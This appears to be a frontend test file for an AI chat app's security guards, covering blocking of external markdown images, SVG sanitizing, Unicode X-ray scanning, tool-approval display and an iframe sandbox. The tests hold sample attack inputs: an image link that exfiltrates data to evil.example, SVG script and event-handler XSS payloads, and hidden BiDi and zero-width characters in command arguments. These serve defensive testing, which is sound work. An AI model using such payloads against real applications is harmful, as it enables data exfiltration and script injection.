import { describe, expect, it, vi } from 'vitest';
import { render, screen } from '@testing-library/react';
import { MarkdownMessage } from '../components/MarkdownMessage';
import { ToolApprovalCard } from '../components/ToolApprovalCard';
import { ArtifactPreviewPane } from '../components/ArtifactPreviewPane';
import { sanitizeMermaidSvg } from '../utils/sanitizeSvg';
import { scanUnicodeXray } from '../utils/unicodeXray';

describe('M2.3 Security Guards (EchoLeak, Mermaid, Unicode X-Ray, ApprovalCard, Artifact Sandbox)', () => {
  it('blocks external Markdown images (zero <img> fetch) while allowing local /api/files and raster data URIs', () => {
    const md = [
      '![leak](https://evil.example/steal?s=1)',
      '![vault](/api/files/123/content)',
      '![raster](data:image/png;base64,iVBORw0KGgo=)',
      '![svg-xss](data:image/svg+xml;base64,PHN2Zy8+)',
    ].join('\n\n');

    const { container } = render(<MarkdownMessage content={md} isDark={true} />);

    // Zero <img> with evil.example or svg data URI
    const imgs = Array.from(container.querySelectorAll('img'));
    expect(imgs).toHaveLength(2);
    expect(imgs[0]).toHaveAttribute('src', '/api/files/123/content');
    expect(imgs[1]).toHaveAttribute('src', 'data:image/png;base64,iVBORw0KGgo=');
    for (const img of imgs) {
      expect(img.getAttribute('src') || '').not.toContain('evil.example');
      expect(img.getAttribute('src') || '').not.toContain('svg+xml');
    }

    // Renders accessible click-to-open external image chip with hostname & full URL
    const chip = screen.getByTestId('external-image-chip');
    expect(chip).toBeInTheDocument();
    expect(chip).toHaveAttribute('href', 'https://evil.example/steal?s=1');
    expect(chip).toHaveAttribute('title', 'https://evil.example/steal?s=1');
    expect(chip.textContent).toContain('evil.example');
  });

  it('scrubs <script>, <foreignObject>, on* handlers, and external xlink:href from Mermaid SVGs', () => {
    const dirtySvg = `
      <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" onload="alert(1)">
        <script>alert("xss")</script>
        <foreignObject width="100" height="100"><div><img src="https://evil.example/p.png" /></div></foreignObject>
        <a xlink:href="https://evil.example/phish" href="https://evil.example/phish" onclick="steal()">
          <rect width="20" height="20" />
        </a>
        <a href="#local-marker"><circle cx="5" cy="5" r="4" /></a>
        <g id="local-marker"><rect width="10" height="10" /></g>
      </svg>
    `;

    const clean = sanitizeMermaidSvg(dirtySvg);
    expect(clean.toLowerCase()).not.toContain('<script');
    expect(clean.toLowerCase()).not.toContain('<foreignobject');
    expect(clean.toLowerCase()).not.toContain('onload=');
    expect(clean.toLowerCase()).not.toContain('onclick=');
    expect(clean).not.toContain('https://evil.example');
    expect(clean).toContain('#local-marker');
  });

  it('surrogate-safe unicodeXray flags BiDi U+202E, Tag U+E0041, ZWSP U+200B, preserves Persian U+200C in prose, and flags U+200C in command args', () => {
    const bidiAndTag = `safe\u202e_hidden_\u{E0041}_\u200B_end`;
    const res = scanUnicodeXray(bidiAndTag, { mode: 'prose' });
    expect(res.hasSuspicious).toBe(true);
    expect(res.uniqueHexCodes).toContain('U+202E');
    expect(res.uniqueHexCodes).toContain('U+E0041');
    expect(res.uniqueHexCodes).toContain('U+200B');
    expect(res.escapedText).toContain('[U+202E]');
    expect(res.escapedText).toContain('[U+E0041]');
    expect(res.escapedText).toContain('[U+200B]');

    // Persian ZWNJ preserved cleanly in prose mode
    const persianProse = 'می\u200cخواهم کتاب\u200cها را بخوانم';
    const proseScan = scanUnicodeXray(persianProse, { mode: 'prose' });
    expect(proseScan.hasSuspicious).toBe(false);
    expect(proseScan.escapedText).toBe(persianProse);

    // Persian ZWNJ flagged in command/file-path mode
    const cmdPath = 'workspace/secret\u200c.txt';
    const cmdScan = scanUnicodeXray(cmdPath, { mode: 'command' });
    expect(cmdScan.hasSuspicious).toBe(true);
    expect(cmdScan.uniqueHexCodes).toContain('U+200C');
    expect(cmdScan.escapedText).toContain('[U+200C]');
  });

  it('ToolApprovalCard renders canonical line-per-arg argv, flags hidden Unicode, and never auto-focuses Approve', () => {
    const onDecision = vi.fn().mockResolvedValue(undefined);
    render(
      <ToolApprovalCard
        isDark={true}
        onDecision={onDecision}
        approval={{
          approval_id: 'apr_sec_1',
          tool_call_id: 'tc_1',
          server_id: 'terminal',
          tool_name: 'opensolen_run_command',
          display_name: 'Run Terminal Command',
          reason: 'Executes a local terminal command.',
          isolation_backend: 'local',
          arguments: {
            executable: 'python',
            args: ['-c', 'print("hi")\u202e', '--flag\u200c'],
            cwd: 'D:\\Projects\\OpenSolen\\workspace',
          },
        }}
      />
    );

    // Canonical non-truncated line-per-arg argv
    expect(screen.getByTestId('canonical-argv')).toBeInTheDocument();
    expect(screen.getByTestId('canonical-argv-item-0').textContent).toContain('python');
    expect(screen.getByTestId('canonical-argv-item-1').textContent).toContain('-c');
    expect(screen.getByTestId('canonical-argv-item-2').textContent).toContain('[U+202E]');
    expect(screen.getByTestId('canonical-argv-item-3').textContent).toContain('[U+200C]');

    // Unicode X-Ray warning banner is visible
    const warning = screen.getByTestId('unicode-xray-warning');
    expect(warning).toBeInTheDocument();
    expect(warning.textContent).toContain('U+202E');
    expect(warning.textContent).toContain('U+200C');

    // Approve button must NEVER be auto-focused on mount
    const approveBtn = screen.getByRole('button', { name: /approve/i });
    expect(document.activeElement).not.toBe(approveBtn);
  });

  it('ArtifactPreviewPane enforces sandbox="allow-scripts" (no allow-same-origin) and injects connect-src none CSP into srcdoc', () => {
    const onClose = vi.fn();
    render(
      <ArtifactPreviewPane
        artifact={{
          language: 'html',
          code: '<html><head><title>Demo</title></head><body><h1>Hello</h1></body></html>',
          title: 'CSP Test',
        }}
        isDark={true}
        onClose={onClose}
      />
    );

    const iframe = screen.getByTitle('HTML Artifact Preview') as HTMLIFrameElement;
    expect(iframe.getAttribute('sandbox')).toBe('allow-scripts');
    const srcDoc = iframe.getAttribute('srcdoc') || '';
    expect(srcDoc).toContain('Content-Security-Policy');
    expect(srcDoc).toContain("connect-src 'none'");
    expect(srcDoc).toContain("default-src 'none'");
    expect(srcDoc).toContain("form-action 'none'");
  });
});
